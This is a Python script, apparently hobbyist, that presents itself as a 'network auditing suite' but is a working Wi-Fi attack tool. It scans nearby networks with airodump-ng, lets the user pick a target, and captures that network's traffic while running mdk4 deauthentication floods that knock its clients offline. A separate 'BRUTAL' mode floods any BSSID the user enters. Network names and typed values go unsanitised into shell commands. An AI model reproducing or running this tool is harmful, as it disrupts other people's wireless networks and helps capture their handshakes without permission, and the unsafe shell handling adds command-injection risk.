#airstrike Network auditing suite (fancy gibberish)
#By Riverside1114 (˶ˆ꒳ˆ˵)

import os
import subprocess
import time
import shutil
import sys
import signal
import csv

# --- GLOBAL CONFIG & SUDO ---
os.environ["QT_LOGGING_RULES"] = "*.warning=false;*.debug=false;qt.*=false"

def check_root():
    if os.geteuid() != 0:
        print("\033[1;31m[!] RUN WITH SUDO: sudo python3 airstrike.py\033[0m")
        sys.exit()

def get_ifaces():
    return [d for d in os.listdir('/sys/class/net/') if d != 'lo' and not d.startswith('eth')]

def run_cmd(cmd, title, x, y):
    # window size and so un yeah
    geom = f"600x450+{x}+{y}"
    full_cmd = f"konsole --qwindowgeometry {geom} --title '{title}' --hold -e /bin/bash -c '{cmd} 2>/dev/null'"
    return subprocess.Popen(full_cmd, shell=True, stderr=subprocess.DEVNULL)

def parse_scan_results():
    """Parses the airodump CSV to show a numbered menu of networks."""
    networks = []
    # airodump BLABLABLA sum wit csv 
    try:
        with open("live_scan-01.csv", "r") as f:
            reader = csv.reader(f)
            for row in reader:
                if len(row) < 14 or "BSSID" in row[0] or not row[0].strip():
                    continue
                # Stop that bih  we hit the Station/Client section
                if "Station MAC" in row[0]:
                    break
                networks.append({
                    'bssid': row[0].strip(),
                    'channel': row[3].strip(),
                    'essid': row[13].strip()
                })
    except FileNotFoundError:
        print("[!] No scan data found. Run DISCOVERY first.")
    return networks

def main():
    check_root()
    os.system('clear')
    print("\033[1;36m[!] AIRSTRIKE MISSION CONTROL - ACTIVE\033[0m\n")
    
    ifaces = get_ifaces()
    for i, n in enumerate(ifaces): print(f" {i}) {n}")
    
    idx = int(input("\nSelection > "))
    selected = ifaces[idx]

    os.system("airmon-ng check kill > /dev/null 2>&1")
    os.system(f"airmon-ng start {selected} > /dev/null 2>&1")
    time.sleep(2)
    
    new_ifaces = get_ifaces()
    mon_iface = next((n for n in new_ifaces if "mon" in n or n == selected), selected)

    while True:
        print(f"\n\033[1;36m[ MONITORING: {mon_iface} ]\033[0m")
        print("1) DISCOVERY  (Scan Area - Press Ctrl+C in THIS window to stop)")
        print("2) SELECT     (Pick target from scan results)")
        print("3) BRUTAL     (MDK4 Flood)")
        print("4) RESTORE & EXIT")
        
        choice = input("\nAction > ")

        if choice == "1":
            # Cleanup old files bc fuck extra pcap files they mess up the place :(
            os.system("rm -f live_scan*")
            print("[*] Scan started. Press Ctrl+C here when you see your target.")
            # Run scan in background and so on
            scan_proc = run_cmd(f"airodump-ng -w live_scan --output-format csv {mon_iface}", "SCANNER", 900, 50)
            try:
                while True: time.sleep(1)
            except KeyboardInterrupt:
                print("\n[*] Parsing scan data...")
                # We don't kill that bih wait for better times

        elif choice == "2":
            nets = parse_scan_results()
            if not nets: continue
            
            print("\n\033[1;33m[ CHOOSE TARGET ]\033[0m")
            for i, n in enumerate(nets):
                print(f" {i}) {n['bssid']} | CH: {n['channel']} | {n['essid']}")
            
            target_idx = int(input("\nTarget ID > "))
            target = nets[target_idx]
            
            # Auto-launch SNIPE bc why not its fznny LOLLL (,,>﹏<,,)
            out = f"cap_{target['essid']}"
            os.system(f"iwconfig {mon_iface} channel {target['channel']}")
            run_cmd(f"airodump-ng --bssid {target['bssid']} -c {target['channel']} -w {out} {mon_iface}", "SNIFFER", 900, 50)
            time.sleep(2)
            run_cmd(f"mdk4 {mon_iface} d -B {target['bssid']} -c {target['channel']}", "MDK4_DEAUTH", 900, 500)

        elif choice == "3":
            b = input("[?] BSSID: ")
            c = input("[?] Channel: ")
            os.system(f"iwconfig {mon_iface} channel {c}")
            run_cmd(f"mdk4 {mon_iface} d -B {b} -c {c} -s 1000", "BRUTAL_MODE", 900, 500)

        elif choice == "4":
            os.system(f"airmon-ng stop {mon_iface} > /dev/null 2>&1")
            os.system("systemctl restart NetworkManager && systemctl restart wpa_supplicant")
            print("[+] SYSTEM RESTORED. DISCONNECTING.")
            break

if __name__ == "__main__":
    try: main()
    except KeyboardInterrupt: pass

#Thanky for using my littde script thanky danky (˶˃ ᵕ ˂˶)

#You MAY modify this code as u Please... But plss include my name in the modified script! (｡•ˇ‸ˇ•｡)

#and government! 凸( •̀_•́ )凸
